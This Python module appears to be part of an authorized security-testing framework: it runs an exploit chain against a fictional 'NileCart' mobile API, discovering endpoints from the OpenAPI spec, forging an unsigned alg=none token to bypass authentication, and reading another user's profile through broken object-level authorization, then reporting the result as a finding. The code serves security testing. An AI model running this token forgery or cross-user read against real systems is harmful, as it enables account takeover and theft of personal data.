"""Live chain: NileCart mobile API weaknesses (R-API-01/02/03).

  1. Recon: fetch the published OpenAPI spec and discover the user endpoint.
  2. Broken authentication (CWE-287 / CWE-347): the API accepts an UNSIGNED token (alg=none), so
     the agent mints a token for a victim uid with no secret and is accepted.
  3. BOLA (CWE-639): /users/{id} returns any user's PII regardless of the token subject.

Each step is proven by a deterministic oracle (the spec lists the path; the victim's own email is
returned) before the chain advances.
"""
from __future__ import annotations

import base64
import json
import sys
import uuid

import httpx

from .allowlist import Allowlist
from .findings import Finding, Step
from .transport import Transport

_VICTIM_UID = "1042"
_VICTIM_EMAIL = "victim@nilecart.test"


def _unsigned_token(uid: str) -> str:
    body = base64.urlsafe_b64encode(json.dumps({"uid": uid}).encode()).decode().rstrip("=")
    return f"eyJhbGciOiJub25lIn0.{body}."


def _json(r: httpx.Response) -> dict:
    return r.json() if r.headers.get("content-type", "").startswith("application/json") else {}


def run_mobile_api_chain(base_url: str, exercise_run_id: str | None = None,
                         allowlist: Allowlist | None = None,
                         client: httpx.Client | None = None) -> Finding:
    allowlist = allowlist or Allowlist.default()
    run_id = exercise_run_id or f"EXR-20261225-{uuid.uuid4().hex[:4].upper()}"
    tx = Transport(allowlist=allowlist, exercise_run_id=run_id)
    steps: list[Step] = []
    owns = client is None
    client = client or httpx.Client(base_url=base_url, timeout=10.0)
    try:
        # Step 1 — discover the API from its OpenAPI spec.
        spec = tx.request("GET", f"{base_url}/api/mobile/v1/openapi.json", client=client)
        has_users = "/api/mobile/v1/users/{user_id}" in spec.text
        steps.append(Step(
            step=1, action="openapi_recon", cwe_id="CWE-200", verified=has_users,
            oracle="response_match",
            evidence="OpenAPI spec published the user-profile endpoint" if has_users
            else "user endpoint not found in spec",
            request={"method": "GET", "url": f"{base_url}/api/mobile/v1/openapi.json"},
            mitre_technique_id="T1190"))

        # Step 2 — broken auth: mint an UNSIGNED token for the victim and get it accepted.
        forged = _unsigned_token(_VICTIM_UID)
        r = tx.request("GET", f"{base_url}/api/mobile/v1/users/{_VICTIM_UID}", client=client,
                       headers={"Authorization": f"Bearer {forged}"})
        auth_broken = r.status_code == 200 and _json(r).get("email") == _VICTIM_EMAIL
        steps.append(Step(
            step=2, action="unsigned_token_accepted", cwe_id="CWE-287", verified=auth_broken,
            oracle="response_match",
            evidence="server accepted a self-minted alg=none token and returned the victim profile"
            if auth_broken else f"forged token rejected; status {r.status_code}",
            request={"method": "GET", "url": f"{base_url}/api/mobile/v1/users/{_VICTIM_UID}",
                     "token": "alg=none, uid=victim (unsigned)"},
            mitre_technique_id="T1078"))

        # Step 3 — BOLA: log in as the attacker, read the victim's profile with the attacker token.
        login = tx.request("POST", f"{base_url}/api/mobile/v1/login", client=client,
                           json={"email": "attacker@nilecart.test"})
        atk = _json(login).get("token", "")
        r = tx.request("GET", f"{base_url}/api/mobile/v1/users/{_VICTIM_UID}", client=client,
                       headers={"Authorization": f"Bearer {atk}"})
        body = _json(r)
        bola = r.status_code == 200 and body.get("email") == _VICTIM_EMAIL and body.get("caller") != _VICTIM_UID
        steps.append(Step(
            step=3, action="bola_read_other_user", cwe_id="CWE-639", verified=bola,
            oracle="response_match",
            evidence=f"attacker ({body.get('caller')}) read victim {_VICTIM_UID} profile incl. email/card"
            if bola else "cross-user read not possible",
            request={"method": "GET", "url": f"{base_url}/api/mobile/v1/users/{_VICTIM_UID}",
                     "as": "attacker token"},
            mitre_technique_id="T1190", state_carried=["session"]))
    finally:
        if owns:
            client.close()

    return Finding(
        target_asset="AST-WEB-SHOP",
        exercise_run_id=run_id,
        title="NileCart mobile API: OpenAPI recon -> unsigned-token auth bypass -> BOLA",
        domain="mobile_api",
        cwe_id="CWE-287",
        stride_category="Spoofing",
        mitre_technique_id="T1190",
        cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N",
        cvss_score=8.2,
        steps=steps,
    )


def main(argv: list[str]) -> int:
    if not argv:
        print(__doc__)
        return 2
    finding = run_mobile_api_chain(argv[0].rstrip("/"), argv[1] if len(argv) > 1 else None)
    print(json.dumps(finding.to_payload(), indent=2))
    print(f"\nexploit_status = {finding.exploit_status}", file=sys.stderr)
    return 0 if finding.verified else 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
